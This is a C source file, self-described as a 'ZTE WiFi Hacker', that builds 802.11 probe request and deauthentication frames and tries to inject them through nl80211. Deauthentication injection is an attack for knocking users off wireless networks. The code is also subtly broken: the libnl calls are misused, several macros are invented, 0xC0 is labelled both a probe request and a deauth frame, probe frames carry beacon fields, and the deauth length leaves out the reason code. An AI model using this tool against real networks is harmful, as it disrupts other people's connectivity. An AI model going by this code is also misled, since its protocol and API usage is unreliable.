/*
 * ZTE WiFi Hacker - Frame Injection via NL80211
 * NL80211_CMD_FRAME injection
 */

#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <linux/nl80211.h>
#include <netlink/genl/genl.h>
#include "inject.h"

#define NL80211_GENL_NAME "nl80211"

/* Frame header */
struct wireless_driver_frame {
    __u8 addr[6];      /* destination address */
    __u8 addr2[6];     /* source address or BSSID */
    __u8 addr3[6];     /* managed: BSSID, P2P: receiver address */
    __u16 control;     /* frame control */
    __u16 duration;
    __u8 sequence;     /* fragment number & sequence number */
    __u8 qos_control;
    __u8 hdrlen;
    __u8 flags;
    __u8 data[0];      /* frame payload */
} __attribute__((packed));

/* Send Probe Request */
int wifi_send_probe_request(const char* iface, const char* ssid, 
                            int channel, uint8_t* bssid) {
    int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_GENERIC);
    if (fd < 0) {
        perror("netlink socket");
        return -1;
    }
    
    /* Build Probe Request frame */
    uint8_t frame[MAX_802_11_FRAME_SIZE];
    size_t frame_len = build_probe_request(frame, ssid, channel, bssid);
    
    /* Send via NL80211 CMD_FRAME */
    struct genlmsghdr *gnlh = genlmsg_put(fd, 0, 0,
                                           genlmsg_lookup_name(NL80211_GENL_NAME),
                                           0, 0, NL80211_CMD_FRAME, 0);
    
    if (!gnlh) {
        perror("genlmsg_put");
        close(fd);
        return -1;
    }
    
    /* Set flags - management frame */
    nla_put_u16(gnlh, NL80211_ATTR_FRAME_CONTROL, WLAN_FC(0, WLAN_STBC_FLAG | 
                   WLAN_QDATA | WLAN_STBC_FLAG | WLAN_TOS_CS0));
    
    /* Frame payload */
    nla_put(gnlh, NL80211_ATTR_FRAME, frame_len, frame);
    
    /* Send message */
    if (genlmsg_send(gnlh, NULL) == -1) {
        perror("genlmsg_send");
        genlmsg_put(fd, 0, 0, genlmsg_lookup_name(NL80211_GENL_NAME), 0, 0,
                    NL80211_CMD_FRAME, 0);
        close(fd);
        return -1;
    }
    
    close(fd);
    return 0;
}

/* Send Deauthentication frame */
int wifi_send_deauth(const char* iface, uint8_t* target_bssid, 
                     uint8_t* src_bssid) {
    uint8_t frame[150];
    size_t len = build_deauth_frame(frame, target_bssid, src_bssid);
    
    int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_GENERIC);
    if (fd < 0) return -1;
    
    struct genlmsghdr *gnlh = genlmsg_put(fd, 0, 0,
                                           genlmsg_lookup_name(NL80211_GENL_NAME),
                                           0, 0, NL80211_CMD_FRAME, 0);
    
    nla_put_u16(gnlh, NL80211_ATTR_FRAME_CONTROL, WLAN_FC(0, WLAN_QDATA));
    nla_put(gnlh, NL80211_ATTR_FRAME, len, frame);
    
    genlmsg_send(gnlh, NULL);
    close(fd);
    
    return 0;
}

/* Build Probe Request frame */
static size_t build_probe_request(uint8_t* frame, const char* ssid, 
                                   int channel, uint8_t* bssid) {
    size_t ssid_len = strlen(ssid);
    size_t pos = 0;
    
    /* Frame Control */
    frame[pos++] = 0xC0;  /* Management frame, probe request */
    frame[pos++] = 0x00;
    
    /* Sequence number */
    frame[pos++] = 0x00;
    frame[pos++] = 0x0C;
    
    /* Destination (broadcast) */
    memcpy(frame + pos, "\x01\x00\x5e\x00\x00\x00", 6);
    pos += 6;
    
    /* Source (own MAC) */
    memcpy(frame + pos, "\x00\x11\x22\x33\x44\x55", 6);
    pos += 6;
    
    /* BSSID (broadcast for probe request) */
    memcpy(frame + pos, "\x01\x00\x5e\x00\x00\x00", 6);
    pos += 6;
    
    /* Timestamp */
    uint32_t timestamp = 0x12345678;
    memcpy(frame + pos, (char*)&timestamp, 4);
    pos += 4;
    
    /* Beacon Interval (100 TU) */
    memcpy(frame + pos, "\x00\x64", 2);
    pos += 2;
    
    /* Capability */
    memcpy(frame + pos, "\x01\x00", 2);
    pos += 2;
    
    /* SSID */
    frame[pos++] = ssid_len;
    memcpy(frame + pos, ssid, ssid_len);
    pos += ssid_len;
    
    return pos;
}

/* Build Deauth frame */
static size_t build_deauth_frame(uint8_t* frame, uint8_t* target_bssid,
                                  uint8_t* src_bssid) {
    size_t pos = 0;
    
    /* Frame Control - Deauth (0xC0) */
    frame[pos++] = 0xC0;
    frame[pos++] = 0x00;
    
    /* Sequence */
    frame[pos++] = 0x00;
    frame[pos++] = 0x00;
    
    /* Dest (target) */
    memcpy(frame + pos, target_bssid, 6);
    pos += 6;
    
    /* Source */
    memcpy(frame + pos, src_bssid, 6);
    pos += 6;
    
    /* BSSID */
    memcpy(frame + pos, src_bssid, 6);
    pos += 6;
    
    /* Timestamp */
    uint32_t ts = 0x12345678;
    memcpy(frame + pos, (char*)&ts, 4);
    pos += 4;
    
    /* Reason code */
    memcpy(frame + pos, "\x00\x00", 2);
    
    return pos;
}
